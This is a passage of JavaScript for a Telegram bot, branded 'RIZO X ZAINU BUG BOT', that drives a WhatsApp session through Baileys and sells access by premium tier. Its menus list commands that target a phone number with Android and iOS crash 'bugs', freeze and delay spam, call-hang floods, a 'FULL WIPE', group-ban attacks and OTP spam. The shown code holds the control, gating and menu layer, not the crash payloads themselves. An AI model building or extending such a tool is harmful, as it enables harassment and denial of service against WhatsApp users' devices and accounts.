    ctx.reply("❌ ☇ Session delete karne mein nakami");
  }
});

// ==========================================
// OWNER / ADMIN CHECK HELPER
// ==========================================
function isOwnerOrAdmin(userId) {
  const sId = userId.toString();
  const isOwner = (sId === ownerID?.toString());
  const isAdmin = adminUsers && adminUsers.map(id => id.toString()).includes(sId);
  return isOwner || isAdmin;
}

bot.command('addprem', async (ctx) => {
    const userId = ctx.from.id;
    if (!isOwnerOrAdmin(userId)) {
        return ctx.reply("❌ ☇ Access sirf owner ya admin ke liye hai!");
    }

    const args = ctx.message.text.split(" ");
    if (args.length < 3) {
        return ctx.reply("🪧 ☇ Format: /addprem 12345678 30");
    }
    const targetId = args[1];
    const duration = parseInt(args[2]);
    if (isNaN(duration)) {
        return ctx.reply("🪧 ☇ Duration days mein number hona chahiye");
    }
    const expiryDate = addPremiumUser(targetId, duration);
    ctx.reply(`✅ ☇ ${targetId} ko ${expiryDate} tak premium user bana diya gaya`);
});

bot.command('delprem', async (ctx) => {
    const userId = ctx.from.id;
    // Agar admin ko bhi delprem dena ho to isOwnerOrAdmin(userId) karein
    if (userId != ownerID) {
        return ctx.reply("❌ ☇ Access sirf owner ke liye hai");
    }
    const args = ctx.message.text.split(" ");
    if (args.length < 2) {
        return ctx.reply("🪧 ☇ Format: /delprem 12345678");
    }
    const targetId = args[1];
    removePremiumUser(targetId);
    ctx.reply(`✅ ☇ ${targetId} ko premium users ki list se hata diya gaya`);
});

bot.command('addgc', async (ctx) => {
    const userId = ctx.from.id;
    if (!isOwnerOrAdmin(userId)) {
        return ctx.reply("❌ ☇ Access sirf owner ya admin ke liye hai!");
    }

    const args = ctx.message.text.split(" ");
    if (args.length < 3) {
        return ctx.reply("🪧 ☇ Format: /addgc -12345678 30");
    }

    const groupId = args[1];
    const duration = parseInt(args[2]);

    if (isNaN(duration)) {
        return ctx.reply("🪧 ☇ Duration days mein number hona chahiye");
    }

    const premiumUsers = loadPremiumUsers();
    const expiryDate = moment().add(duration, 'days').tz('Asia/Jakarta').format('DD-MM-YYYY');

    premiumUsers[groupId] = expiryDate;
    savePremiumUsers(premiumUsers);

    ctx.reply(`✅ ☇ ${groupId} ko ${expiryDate} tak premium group bana diya gaya`);
});

bot.command('delgc', async (ctx) => {
    const userId = ctx.from.id;
    if (!isOwnerOrAdmin(userId)) {
        return ctx.reply("❌ ☇ Access sirf owner ya admin ke liye hai!");
    }

    const args = ctx.message.text.split(" ");
    if (args.length < 2) {
        return ctx.reply("🪧 ☇ Format: /delgc -12345678");
    }

    const groupId = args[1];
    const premiumUsers = loadPremiumUsers();

    if (premiumUsers[groupId]) {
        delete premiumUsers[groupId];
        savePremiumUsers(premiumUsers);
        ctx.reply(`✅ ☇ ${groupId} ko premium groups ki list se hata diya gaya`);
    } else {
        ctx.reply(`🪧 ☇ ${groupId} premium list mein nahi hai`);
    }
});

// 1. Bot response speed check
bot.command('ping', async (ctx) => {
    const start = Date.now();
    const sentMessage = await ctx.reply('Response speed check ho rahi hai...');
    const latency = Date.now() - start;
    await ctx.telegram.editMessageText(
        ctx.chat.id,
        sentMessage.message_id,
        undefined,
        `pong! 🏓\nResponse: ${latency}ms`
    );
});

// 2. Bot ka naam badalna (Telegram API / BotFather)
bot.command('setname', async (ctx) => {
if (ctx.from.id != ownerID) {
    return ctx.reply("❌ ☇ Access sirf owner ke liye hai");
}
    
    const newName = ctx.message.text.split(' ').slice(1).join(' ');
    if (!newName) {
        return ctx.reply('Galat format!\nMisaal: /setname NayaBotNaam');
    }
    try {
        // Note: Code ke zariye naam badalne ke liye khas access ya BotFather zaroori hai
        await ctx.telegram.setMyName(newName);
        await ctx.reply(`✅ Bot ka naam badal kar yeh kar diya gaya: ${newName}`);
    } catch (error) {
        await ctx.reply(`❌ Bot ka naam badalne mein nakami: ${error.message}`);
    }
});

// 3. Bot ki bio badalna
bot.command('setbio', async (ctx) => {
  if (ctx.from.id != ownerID) {
    return ctx.reply("❌ ☇ Access sirf owner ke liye hai");
}
  
  const text = ctx.message.text || "";
  const match = text.match(/^\/setbio(?:\s+(.+))?/);
  const newBio = match ? match[1] : "";

  if (!newBio) {
    return ctx.reply('⚠️ Baraye meharbani nayi bio likhein.\nMisaal: /setbio Yeh mere bot ki nayi bio hai.');
  }

  try {
    // Bot profile ki short description/bio badalne ke liye setMyShortDescription
    await ctx.telegram.setMyShortDescription(newBio);

    await ctx.reply(`✅ Bot ki profile bio badal di gayi:\n\n"<i>${newBio}</i>"`, { parse_mode: "HTML" });
  } catch (error) {
    console.error("Bio badalne mein nakami:", error);
    await ctx.reply(`❌ Bio badalne mein nakami: ${error.message}`);
  }
});

// 4. Bot ki profile photo badalna (/setpp)
const { input } = require('telegraf');

bot.command('setpp', async (ctx) => {
  if (ctx.from.id != ownerID) {
    return ctx.reply("❌ ☇ Access sirf owner ke liye hai");
}

  const replyMessage = ctx.message.reply_to_message;
  
  if (!replyMessage || !replyMessage.photo) {
    return ctx.reply('Bot ki profile photo badalne ke liye kisi photo par /setpp caption ke sath reply karein.');
  }

  try {
    // 1. Sabse high quality photo ka file_id lein
    const photos = replyMessage.photo;
    const fileId = photos[photos.length - 1].file_id;

    // 2. Telegram se file link lein
    const fileLink = await ctx.telegram.getFileLink(fileId);

    // 3. Image Buffer mein download karein
    const imageRes = await fetch(fileLink.href);
    const arrayBuffer = await imageRes.arrayBuffer();
    const buffer = Buffer.from(arrayBuffer);

    // 4. Telegraf ke input.fromBuffer se profile photo badlein
    await ctx.telegram.setMyProfilePhoto({
      photo: input.fromBuffer(buffer, 'bot_avatar.jpg')
    });

    await ctx.reply('✅ Bot ki profile photo kamyabi se badal di gayi!');
  } catch (error) {
    console.error("Profile photo badalne mein nakami:", error);
    await ctx.reply(`❌ Profile photo badalne mein nakami: ${error.message}`);
  }
});

// ====================== UPTIME ======================
const getUptime = () => {
  const s = Math.floor(process.uptime());
  const days = Math.floor(s / 86400);
  const hours = Math.floor((s % 86400) / 3600);
  const minutes = Math.floor((s % 3600) / 60);
  return `${days} Din,${hours} Ghante,${minutes} Minute`;
};

const getUserStatusLabel = (userId, chatId) => {
  const uid = userId.toString();
  if (ownerID && uid === ownerID.toString()) return "Owner";
  if (checkAdminUser(uid)) return "Admin";
  if (isPremiumUser(uid, chatId)) return "Private series";
  return "Free User";
};

const buildHeaderBlock = (ctx) => {
  const userId = ctx?.from?.id?.toString() || "";
  const chatId = ctx?.chat?.id ?? "";
  const statusLabel = typeof getUserStatusLabel === "function"
    ? getUserStatusLabel(userId, chatId)
    : "Free User";
  const runtime = typeof getUptime === "function"
    ? getUptime()
    : "0 Din,0 Ghante,0 Minute";

  return `<blockquote>╔─═⊱   亗 <b>𝚁𝙸𝚉𝙾 𝚇 𝚉𝙰𝙸𝙽𝚄 x 𝙽𝙾𝙱𝙸𝚃𝙰 𝙱𝚄𝙶 𝙱𝙾𝚃</b> 亗   ─═⬡
║⎔ 𝗗𝗲𝘃𝗲𝗹𝗼𝗽𝗲𝗿 : @rizohacker34
║⎔ 𝗩𝗲𝗿𝘀𝗶𝗼𝗻 : <b>22 𝙉𝙀𝙒</b>
║⎔ 𝗣𝗹𝗮𝘁𝗳𝗼𝗿𝗺 : <b>Telegram</b>
║⎔ 𝗦𝘁𝗮𝘁𝘂𝘀 : <b>${statusLabel}</b>
║⎔ 𝗥𝘂𝗻𝘁𝗶𝗺𝗲 : <b>${runtime}</b>
┗━━━━━━━━━━━━━⬡</blockquote>`;
};

// ====================== WHATSAPP CONNECTION ======================
let isStartingSesi = false;
const startSesi = async () => {
    if (isStartingSesi) return;
    isStartingSesi = true;
    try {
        if (sock && sock.ev) {
            try { sock.ev.removeAllListeners(); } catch (e) {}
        }
        const store = makeInMemoryStore({
            logger: require('pino')().child({ level: 'silent', stream: 'store' })
        });
        const { state, saveCreds } = await useMultiFileAuthState("./session");
        const { version } = await fetchLatestBaileysVersion();

        const connectionOptions = {
            version,
            keepAliveIntervalMs: 25000,
            connectTimeoutMs: 60000,
            defaultQueryTimeoutMs: undefined,
            retryRequestDelayMs: 500,
            markOnlineOnConnect: false,
            syncFullHistory: false,
            printQRInTerminal: !usePairingCode,
            logger: pino({ level: "silent" }),
            auth: state,
            browser: ['Mac OS', 'Safari', '10.15.7'],
            getMessage: async (key) => ({
                conversation: 'Netrality',
            }),
        };

        sock = makeWASocket(connectionOptions);

        sock.ev.on("messages.upsert", async (m) => {
            try {
                if (!m || !m.messages || !m.messages[0]) return;
            } catch (error) {}
        });

        sock.ev.on('creds.update', saveCreds);
        store.bind(sock.ev);

        sock.ev.on('connection.update', async (update) => {
            const { connection, lastDisconnect } = update;

            if (connection === 'open') {
                isWhatsAppConnected = true;
                console.log(chalk.green('✅ WhatsApp Sender Connect Ho Gaya!'));

                if (lastPairingMessage) {
                    const currentPairing = lastPairingMessage;
                    lastPairingMessage = null;
                    const connectedMenu = `
<blockquote><pre>⡡═―—⊱ ⎧ 𝚁𝙸𝚉𝙾 𝚇 𝚉𝙰𝙸𝙽𝚄 𝙱𝚄𝙶 𝙱𝙾𝚃 ⎭ ⊰―—═⡡</pre></blockquote>
⌑ Number: ${currentPairing.phoneNumber}
⌑ Pairing Code: ${currentPairing.pairingCode}
⌑ Status: Connected`;

                    try {
                        await bot.telegram.editMessageCaption(
                            currentPairing.chatId,
                            currentPairing.messageId,
                            undefined,
                            connectedMenu,
                            { parse_mode: "HTML" }
                        );
                    } catch (e) {}
                }
            }

            if (connection === 'close') {
                isWhatsAppConnected = false;
                const statusCode = lastDisconnect?.error?.output?.statusCode;
                const shouldReconnect = statusCode !== DisconnectReason.loggedOut;
                console.log(
                    chalk.red('WhatsApp connection disconnect ho gaya:'),
                    shouldReconnect ? `Device dobara link karne ki koshish (${statusCode || 'unknown'})` : 'Baraye meharbani device dobara link karein'
                );
                if (shouldReconnect) {
                    setTimeout(() => {
                        startSesi();

// Restore user phone map from disk
try {
  const umap = loadUserSessionsMap();
  for (const [uid, phone] of Object.entries(umap || {})) {
    userPhoneMap.set(String(uid), String(phone));
  }
  console.log(chalk.cyan(`User session map loaded: ${userPhoneMap.size}`));
} catch (e) {}

                    }, 3000);
                }
            }
        });
    } finally {
        isStartingSesi = false;
    }
};


//============( CHECK ) =======\\

const checkWhatsAppConnection = (ctx, next) => {
    const userSock = getSockForUser(ctx.from.id);
    if (!userSock) {
        ctx.reply("🪧 ☇ Aapka sender connect nahi hai. Pehle /pair 62××× se apna number connect karein");
        return;
    }
    // inject for handlers that still use global sock
    ctx.userSock = userSock;
    next();
};

const checkCooldown = (ctx, next) => {
    const userId = ctx.from.id
    const now = Date.now()

    if (userCooldowns.has(userId)) {
        const lastUsed = userCooldowns.get(userId)
        const diff = (now - lastUsed) / 1000

        if (diff < cooldown) {
            const remaining = Math.ceil(cooldown - diff)
            ctx.reply(`⏳ ☇ Baraye meharbani ${remaining} seconds intezar karein`)
            return
        }
    }

    userCooldowns.set(userId, now)
    next()
}

const checkPremium = (ctx, next) => {
    // User ID aur chat ID dono bhejein
    if (!isPremiumUser(ctx.from.id, ctx.chat.id)) {
        return ctx.reply("❌ ☇ Access sirf premium ke liye hai");
    }
    next();
};


// ====================== MENU ACCESS ======================
const canAccessLosEngglesMenu = (userId, chatId) => {
  const sId = String(userId || "");
  const isDevOwner = Boolean(ownerID && sId === String(ownerID)) ||
    (Array.isArray(OWNER_IDS) && OWNER_IDS.map(String).includes(sId));
  const isAdmin = typeof checkAdminUser === "function" ? checkAdminUser(sId) : false;
  const isPrem = typeof isPremiumUser === "function" ? isPremiumUser(sId, chatId) : false;
  return isDevOwner || isAdmin || isPrem;
};

const INTRO_KEYBOARD = [
  [
    { text: "🔑 𝚁𝙸𝚉𝙾 𝚇 𝚉𝙰𝙸𝙽𝚄 𝙱𝚄𝙶 𝙱𝙾𝚃 Menu Kholein", callback_data: "open_losenggles_menu", style: "primary" }
  ]
];

const renderMainMenuCaption = (userId, chatId) => {
  const statusLabel = getUserStatusLabel(userId, chatId);
  const runtime = getUptime();

  return `<blockquote>╔─═⊱   亗 <b>𝚁𝙸𝚉𝙾 𝚇 𝚉𝙰𝙸𝙽𝚄 x 𝙽𝙾𝙱𝙸𝚃𝙰 𝙱𝚄𝙶 𝙱𝙾𝚃</b> 亗   ─═⬡
║⎔ 𝗗𝗲𝘃𝗲𝗹𝗼𝗽𝗲𝗿 : @rizohacker34
║⎔ 𝗩𝗲𝗿𝘀𝗶𝗼𝗻 : <b>22 𝙉𝙀𝙒</b>
║⎔ 𝗣𝗹𝗮𝘁𝗳𝗼𝗿𝗺 : <b>Telegram</b>
║⎔ 𝗦𝘁𝗮𝘁𝘂𝘀 : <b>${statusLabel}</b>
║⎔ 𝗥𝘂𝗻𝘁𝗶𝗺𝗲 : <b>${runtime}</b>
┗━━━━━━━━━━━━━⬡
<b># sᴇʟᴇᴄᴛ ᴛʜᴇ ʙᴜᴛᴛᴏɴ ᴛᴏ sʜᴏᴡ ᴍᴇɴᴜ.</b></blockquote>`;
};

// ====================== MAIN MENU (START INTRO + MENU BUTTON) ======================
bot.start(async (ctx) => {
  try {
    const userId = ctx.from.id.toString();
    const chatId = ctx.chat.id;
    const hasAccess = canAccessLosEngglesMenu(userId, chatId);

    if (ctx.chat.type === 'private' && !hasAccess) {
      if (typeof ownerID !== 'undefined') {
        const user = ctx.from;
        const userName = user.first_name
          ? `${user.first_name} (${user.username ? '@' + user.username : 'Username nahi hai'})`
          : 'Bina Naam';

        await ctx.telegram.sendMessage(
          ownerID,
          `Non-premium user ne private chat mein bot use karne ki koshish ki:\n\n` +
          `👤 *Naam:* ${userName}\n` +
          `🆔 *ID:* \`${user.id}\`\n` +
          `🔗 *Link:* tg://user?id=${user.id}`,
          { parse_mode: 'Markdown' }
        ).catch(err => console.error("Owner ko start report bhejne mein error:", err));
      }
    }

    
    const introMessage = `<blockquote>╭─❖ <b>Khushamdeed! ♛ Naye 𝚁𝙸𝚉𝙾 𝚇 𝚉𝙰𝙸𝙽𝚄 x 𝙽𝙾𝙱𝙸𝚃𝙰 𝙱𝚄𝙶 𝙱𝙾𝚃 mein aapka swagat hai.</b>
│ ⚿ <i>Har feature aur bug ka poora faida uthayein.</i>
╰─⬡ ↳ ═════════════════════════</blockquote>

<blockquote>╔─═⊱ <b>ISTEMAAL KA TARIQA</b>
║ ↳ Bug menu use karne se pehle Sender add karein
║ ↳ Bot ka kaam set karne ke liye setting menu mein jayein
║ ↳ Feature chalate waqt sahi command format use karein.
╠─═⊱ <b>SCRIPT KA MAQSAD</b>
║ ↳ WhatsApp par crash test karna
║ ↳ WhatsApp bug testing karna
┗━━━━━━━━━━━━━⬡ ❖</blockquote>`;

await ctx.replyWithPhoto(getRandomImage(), {
  caption: introMessage,
  parse_mode: "HTML",
  reply_markup: { inline_keyboard: INTRO_KEYBOARD },
});

stopBlink(chatId);
  } catch (error) {
    console.error("Start handler mein error:", error);
  }
});

// ====================== OPEN MENU BUTTON ======================
bot.action("open_losenggles_menu", async (ctx) => {
  const userId = ctx.from.id.toString();
  const chatId = ctx.chat.id;

  if (!canAccessLosEngglesMenu(userId, chatId)) {
    return ctx.answerCbQuery(
      "⛔ Access mana hai! Ye button sirf owner aur added users ke liye hai.",
      { show_alert: true }
    );
  }

  await ctx.answerCbQuery(" 𝚁𝙸𝚉𝙾 𝚇 𝚉𝙰𝙸𝙽𝚄 𝙱𝚄𝙶 𝙱𝙾𝚃 Menu khul raha hai...").catch(() => {});
  const mainMenuMessage = renderMainMenuCaption(userId, chatId);

  try {
    await ctx.editMessageCaption(mainMenuMessage, {
      parse_mode: "HTML",
      reply_markup: { inline_keyboard: MAIN_MENU_KEYBOARD },
    });
    startBlink(ctx, ctx.callbackQuery.message.message_id);
  } catch (err) {
    const newMsg = await ctx.replyWithPhoto(getRandomImage(), {
      caption: mainMenuMessage,
      parse_mode: "HTML",
      reply_markup: { inline_keyboard: MAIN_MENU_KEYBOARD },
    });
    startBlink(ctx, newMsg.message_id);
  }
});

// 0. Developer Menu Handler
bot.action("developer_menu", async (ctx) => {
  await ctx.answerCbQuery().catch(() => {});

  const devMenu = `<blockquote>╔─═⊱ <b>𝐏͢𝐑𝜣͢𝐃⃕𝐔᷼𝐊 @rizohacker34</b> || ─═⬡
║<b>𝗢𝘄𝗻𝗲𝗿</b> : @rizohacker34
│⎔ <b>jasabug</b>
│⎔ <b>jasa rename sc</b>
║⎔ <b>mie ayam</b>
║⎔ <b>sate kambing</b>
|| ⎔ <b>panel private</b>
║⎔ <b>nokos</b>
┗━━━━━━━━━━━━━━━⬡</blockquote>`;

  const keyboard = {
    inline_keyboard: [
      [
        { text: "⎌ Main Menu Par Wapas", callback_data: "back", style: "danger" }
      ]
    ],
  };

  try {
    await ctx.editMessageCaption(devMenu, { parse_mode: "HTML", reply_markup: keyboard });
  } catch (err) {
    await ctx.reply(devMenu, { parse_mode: "HTML", reply_markup: keyboard });
  }
});

// XSETTINGS button se session restart handler
bot.action("restart_sesi_btn", async (ctx) => {
  if (!isOwnerOrAdmin(ctx.from.id)) {
    return ctx.answerCbQuery("❌ Access sirf owner/admin ke liye hai!", { show_alert: true });
  }
  await ctx.answerCbQuery("🔄 WhatsApp session restart ho raha hai...", { show_alert: true });
  try {
    const sessionDirs = ["./session", "./sessions"];
    for (const dir of sessionDirs) {
      if (fs.existsSync(dir)) {
        fs.rmSync(dir, { recursive: true, force: true });
      }
    }
    await ctx.reply("✅ ☇ Session delete ho gaya, panel restart ho raha hai...");
    setTimeout(() => {
      process.exit(1);
    }, 2000);
  } catch (err) {
    await ctx.reply("❌ ☇ Session restart karne mein nakami.");
  }
});

// 1. XSETTINGS / Owner Menu Part 1
bot.action("owner_menu_1", async (ctx) => {
  await ctx.answerCbQuery().catch(() => {});

  const menu1 = `${buildHeaderBlock(ctx)}

<blockquote>╔─═⊱ <b>OWNER ACCESS</b></blockquote>
│/addadmin - <b>Admin add karein</b>
║/deladmin - <b>Admin remove karein</b>
│/listadmin - <b>Admin list</b>
║/addprem - <b>Premium user add karein</b>
│/delprem - <b>Premium user remove karein</b>
║/listprem - <b>Premium users list</b>
│/setcd - <b>Bugs ka delay set karein</b>
║/pair - <b>Apna sender connect (har user)</b>
│/addsender - <b>Sender add (alias /pair)</b>
║/mysender - <b>Apna sender status</b>
│/delsender - <b>Apna sender delete</b>
║/broadcast - <b>Sab users ko message</b>
│/usersstatus - <b>All users + senders status</b>
║/status - <b>Sender status check karein</b>
┗━━━━━━━━━━━━━━⬡

<blockquote>╔─═⊱ <b>SYSTEM FEATURES</b></blockquote>
│/resetsession - <b>Panel restart</b>
║/delsesi - <b>WhatsApp session delete karein</b>
│/blockcmd - <b>CMD block karein</b>
║/unblockcmd - <b>Block hatayein</b>
│/listblockcmd - <b>Block list</b>
║/addgc - <b>Group premium</b>
│/delgc - <b>Group premium hatayein</b>
║/anticulik - <b>Anti culik</b>
┗━━━━━━━━━━━━━━━⬡`;

  const keyboard = {
    inline_keyboard: [
      [
        { text: "🔄 RESTART SESI", callback_data: "restart_sesi_btn", style: "primary" }
      ],
      [
        { text: "➡️ Bot & Channel Settings", callback_data: "owner_menu_2", style: "primary" }
      ],
      [
        { text: "⎌ Main Menu Par Wapas", callback_data: "back", style: "danger" }
      ]
    ],
  };

  try {
    await ctx.editMessageCaption(menu1, { parse_mode: "HTML", reply_markup: keyboard });
  } catch (err) {
    await ctx.reply(menu1, { parse_mode: "HTML", reply_markup: keyboard });
  }
});

// 2. XSETTINGS Part 2 (Bot profile aur lazmi join channel settings)
bot.action("owner_menu_2", async (ctx) => {
  await ctx.answerCbQuery().catch(() => {});

  const menu2 = `${buildHeaderBlock(ctx)}

<blockquote>╔─═⊱ <b>BOT SETTINGS</b></blockquote>
│/setname - <b>Bot ka naam badlein</b>
║/setbio - <b>Bot ki bio badlein</b>
│/setpp - <b>Bot ki photo badlein</b>
║/ping - <b>Server response check karein</b>
│/cekprem - <b>Premium status check karein</b>
┗━━━━━━━━━━━━━━⬡

<blockquote>╔─═⊱ <b>CHANNEL SETTINGS</b></blockquote>
│/addchannel - <b>Channel add karein</b>
║/delchannel - <b>Channel hatayein</b>
│/listchannel - <b>Channels list</b>
┗━━━━━━━━━━━━━━━⬡`;

  const keyboard = {
    inline_keyboard: [
      [
        { text: "⬅️ Main Settings Par Wapas", callback_data: "owner_menu_1", style: "primary" }
      ],
      [
        { text: "⎌ Main Menu Par Wapas", callback_data: "back", style: "danger" }
      ]
    ],
  };

  try {
    await ctx.editMessageCaption(menu2, { parse_mode: "HTML", reply_markup: keyboard });
  } catch (err) {
    await ctx.reply(menu2, { parse_mode: "HTML", reply_markup: keyboard });
  }
});

// 3. XTOOLS / All Menu
bot.action("all_menu", async (ctx) => {
  await ctx.answerCbQuery().catch(() => {});

  const allMenuMessage = `${buildHeaderBlock(ctx)}

<blockquote>╔─═⊱ <b>TOOLS MENU</b></blockquote>
║/info - <b>Telegram info</b>
│/tourl - <b>Photo ko URL link mein badlein</b>
║/cekfunc - <b>Function check karein</b>
│/fixerror - <b>Function error fix karein</b>
║/cekwa - <b>WhatsApp ban check karein</b>
│/tiktok - <b>TikTok video download karein</b>
║/pinterest - <b>Images search karein</b>
│/stalkff - <b>Free Fire account check karein</b>
┗━━━━━━━━━━━━━━━⬡

<blockquote>╔─═⊱ <b>FUN MENU</b></blockquote>
│/brat - <b>Text ko sticker mein badlein</b>
│/play - <b>Music chalayein</b>
│/jadihitam - <b>Image ko dark/black karein</b>
│/jadianime - <b>Anime style mein badlein</b>
│/iqc - <b>iPhone screenshot</b>
┗━━━━━━━━━━━━━━━⬡`;

  const keyboard = {
    inline_keyboard: [
      [
        { text: "⎌ Main Menu Par Wapas", callback_data: "back", style: "danger" }
      ]
    ],
  };

  try {
    await ctx.editMessageCaption(allMenuMessage, { parse_mode: "HTML", reply_markup: keyboard });
  } catch (err) {
    await ctx.replyWithPhoto(getRandomImage(), {
      caption: allMenuMessage,
      parse_mode: "HTML",
      reply_markup: keyboard,
    });
  }
});

// 4. XBUGS / Bug Menu
// Page marker button handler
bot.action("noop", async (ctx) => {
  await ctx.answerCbQuery().catch(() => {});
});

bot.action("bug_menu", async (ctx) => {
  await ctx.answerCbQuery().catch(() => {});

  const menu1 = `${buildHeaderBlock(ctx)}

<blockquote>╔─═⊱ <b>SPECIAL BUG</b></blockquote>
║ /rizoxforce - 628xx | <b>Force close android (spam)</b>
║ /rizoxhard - 628xx | <b>RIZO XHARD — hard delay</b>
║ /rizofreeze - 628xx | <b>Freeze / jam delay</b>
┗━━━━━━━━━━━━━⬡

<blockquote>╠─═⊱ <b>BUG GROUP</b></blockquote>
║ /bannir - linkgroup | <b>Group ban (sender safe)</b>
║ /rizogname - linkgroup | <b>Name fuck by RIZO + GC ban</b>
┗━━━━━━━━━━━━━⬡

<blockquote>╠─═⊱ <b>DELAY TYPE</b></blockquote>
║ /rizodelay - 628xx | <b>RIZO DELAY v1 (spam)</b>
║ /rizoxflow - 628xx | <b>RIZO XFLOW delay v2 (spam)</b>
┗━━━━━━━━━━━━━⬡`;

  const keyboard = {
    inline_keyboard: [
      [
        { text: "𓅓 1/2", callback_data: "noop", style: "danger" },
        { text: "𓆉 (⌾) Next page", callback_data: "bug_menu_2", style: "success" }
      ],
      [
        { text: "⎌ Main Menu Par Wapas", callback_data: "back", style: "danger" }
      ]
    ],
  };

  try {
    await ctx.editMessageCaption(menu1, { parse_mode: "HTML", reply_markup: keyboard });
  } catch (err) {
    await ctx.replyWithPhoto(getRandomImage(), { caption: menu1, parse_mode: "HTML", reply_markup: keyboard });
  }
});

bot.action("bug_menu_1", async (ctx) => {
  await ctx.answerCbQuery().catch(() => {});

  const menu1 = `${buildHeaderBlock(ctx)}

<blockquote>╔─═⊱ <b>SPECIAL BUG</b></blockquote>
║ /rizoxhard - 628xx | <b>RIZO XHARD — hard delay</b>
║ /rizofreeze - 628xx | <b>Freeze / jam delay</b>
┗━━━━━━━━━━━━━⬡

<blockquote>╠─═⊱ <b>BUG GROUP</b></blockquote>
║ /bannir - linkgroup | <b>Group ban (sender safe)</b>
║ /rizogname - linkgroup | <b>Name fuck by RIZO + GC ban</b>
┗━━━━━━━━━━━━━⬡

<blockquote>╠─═⊱ <b>DELAY TYPE</b></blockquote>
║ /rizodelay - 628xx | <b>RIZO DELAY v1 (spam)</b>
║ /rizoxflow - 628xx | <b>RIZO XFLOW delay v2 (spam)</b>
┗━━━━━━━━━━━━━⬡`;

  const keyboard = {
    inline_keyboard: [
      [
        { text: "𓅓 1/2", callback_data: "noop", style: "danger" },
        { text: "𓆉 (⌾) Next page", callback_data: "bug_menu_2", style: "success" }
      ],
      [
        { text: "⎌ Main Menu Par Wapas", callback_data: "back", style: "danger" }
      ]
    ],
  };

  try {
    await ctx.editMessageCaption(menu1, { parse_mode: "HTML", reply_markup: keyboard });
  } catch (err) {
    await ctx.replyWithPhoto(getRandomImage(), { caption: menu1, parse_mode: "HTML", reply_markup: keyboard });
  }
});

bot.action("bug_menu_2", async (ctx) => {
  await ctx.answerCbQuery().catch(() => {});

  const menu2 = `${buildHeaderBlock(ctx)}

<blockquote>╔─═⊱ <b>IOS MENU</b></blockquote>
║ /rizoios - 628xx | <b>iOS force close (spam)</b>
║ /rizocrash - 628xx | <b>iPhone crash</b>
┗━━━━━━━━━━━━━⬡

<blockquote>╠─═⊱ <b>HANG / CALL</b></blockquote>
║ /rizohang - 628xx | <b>Hang call flood</b>
║ /rizohang2 - 628xx | <b>Hang offer + mentions</b>
║ /rizohangf - 628xx | <b>Hang freeze hybrid</b>
║ /rizohangl - 628xx | <b>Hang contacts loop</b>
║ /rizohangx - 628xx | <b>Hang viewOnce bomb</b>
║ /rizohangmax - 628xx | <b>All hang stack</b>
║ /rizolock - 628xx | <b>Chat lock / invis lock</b>
║ /rizowipe - 628xx | <b>FULL WIPE — saari bugs</b>
║ /rizomax - 628xx | <b>Alias full wipe</b>
┗━━━━━━━━━━━━━⬡

<blockquote>╠─═⊱ <b>EXTRA MENU</b></blockquote>
║ /spamXotp - 628xx | <b>WhatsApp par OTP spam request</b>
╠ /testfunction | 62××× loop reply function | <b>Apna function test karein</b>
┗━━━━━━━━━━━━━⬡`;

  const keyboard = {
    inline_keyboard: [
      [
        { text: "𓅓 2/2", callback_data: "noop", style: "danger" },
        { text: "𓆉 (⌾) Next page", callback_data: "bug_menu_1", style: "success" }
      ],
      [
        { text: "⬅️ Page 1 Par Wapas", callback_data: "bug_menu_1", style: "primary" }
      ],
      [
        { text: "⎌ Main Menu Par Wapas", callback_data: "back", style: "danger" }
      ]
    ],
  };

  try {
    await ctx.editMessageCaption(menu2, { parse_mode: "HTML", reply_markup: keyboard });
  } catch (err) {
    await ctx.replyWithPhoto(getRandomImage(), { caption: menu2, parse_mode: "HTML", reply_markup: keyboard });
  }
});


// ====================== BACK (BLINKING) ======================
bot.action("back", async (ctx) => {
  const userId = ctx.from.id.toString();
  const chatId = ctx.chat.id;

  if (!canAccessLosEngglesMenu(userId, chatId)) {
    return ctx.answerCbQuery(
      "⛔ Access mana hai! Ye menu sirf owner aur added users ke liye hai.",
      { show_alert: true }
    );
  }

  await ctx.answerCbQuery().catch(() => {});
  const mainMenuMessage = renderMainMenuCaption(userId, chatId);

  try {
    await ctx.editMessageCaption(mainMenuMessage, {
      parse_mode: "HTML",
      reply_markup: { inline_keyboard: MAIN_MENU_KEYBOARD },
    });
    startBlink(ctx, ctx.callbackQuery.message.message_id);
  } catch (err) {
    const newMsg = await ctx.replyWithPhoto(getRandomImage(), {
      caption: mainMenuMessage,
      parse_mode: "HTML",
      reply_markup: { inline_keyboard: MAIN_MENU_KEYBOARD },
    });
    startBlink(ctx, newMsg.message_id);
  }
});

// ====================== TOOLS COMMANDS ======================
bot.command("info", async (ctx) => {
  const user = ctx.from;
  const fullName = [user.first_name, user.last_name].filter(Boolean).join(" ");
  const usernameText = user.username ? `@${user.username}` : "ᴋᴏɪ ɴᴀʜɪ";
  const profileUrl = user.username ? `https://t.me/${user.username}` : `tg://openmessage?user_id=${user.id}`;

  const text = `<blockquote>ᴜsᴇʀ ɪɴғᴏ</blockquote>
• ɴᴀᴀᴍ: ${fullName}
• ᴜsᴇʀɴᴀᴍᴇ: ${usernameText}
• ɪᴅ: <code>${user.id}</code>`;

  await ctx.reply(text, {
    parse_mode: 'HTML',
    reply_to_message_id: ctx.message.message_id,
    reply_markup: {
      inline_keyboard: [
        [{ text: "ᴛᴇʟᴇɢʀᴀᴍ ᴘʀᴏғɪʟᴇ", url: profileUrl }]
      ]
    }
  });
});

const escapeHtml = (str = "") =>
  String(str)
    .replace(/&/g, "&amp;")
    .replace(/</g, "&lt;")
    .replace(/>/g, "&gt;")
    .replace(/"/g, "&quot;");

const withTimeout = (promise, ms = 12000, label = "timeout") =>
  Promise.race([
    promise,
    new Promise((_, reject) =>
      setTimeout(() => reject(new Error(label)), ms)
    ),
  ]);

// /cekwa check ke liye alag socket path
const getCekWaSocket = () => {
  const connectedFlag =
    typeof isWhatsAppConnected !== "undefined" ? Boolean(isWhatsAppConnected) : true;

  if (typeof sock !== "undefined" && sock && typeof sock.onWhatsApp === "function") {
    if (connectedFlag || sock.user) return sock;
  }

  return null;
};

const queryWaNumberStatus = async (waSock, jid) => {
  const results = await withTimeout(
    waSock.onWhatsApp(jid),
    12000,
    "onWhatsApp timeout"
  );
  const info = Array.isArray(results) ? results[0] : null;

  if (!info || !info.exists) {
    return { exists: false, jid, bio: null };
  }

  let bio = null;
  try {
    const statusData = await withTimeout(
      waSock.fetchStatus(info.jid),
      5000,
      "fetchStatus timeout"
    );
    if (statusData?.status) bio = statusData.status;
  } catch {}

  return { exists: true, jid: info.jid, bio };
};

bot.command("cekwa", async (ctx) => {
  const rawInput =
